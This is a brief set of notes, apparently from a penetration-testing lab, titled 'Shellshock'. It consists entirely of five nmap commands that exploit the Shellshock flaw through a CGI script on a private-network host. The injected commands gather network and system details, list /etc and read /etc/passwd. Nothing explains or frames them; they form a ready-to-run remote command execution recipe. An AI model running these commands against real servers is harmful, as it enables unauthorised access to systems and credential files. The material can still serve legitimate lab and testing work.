Shellshock:

* sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /sbin/ifconfig" 10.0.5.23
* sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/uname -r" 10.0.5.23
* sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/cat /etc/centos-release" 10.0.5.23
* sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/ls /etc/" 10.0.5.23
* sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/cat /etc/passwd" 10.0.5.23 


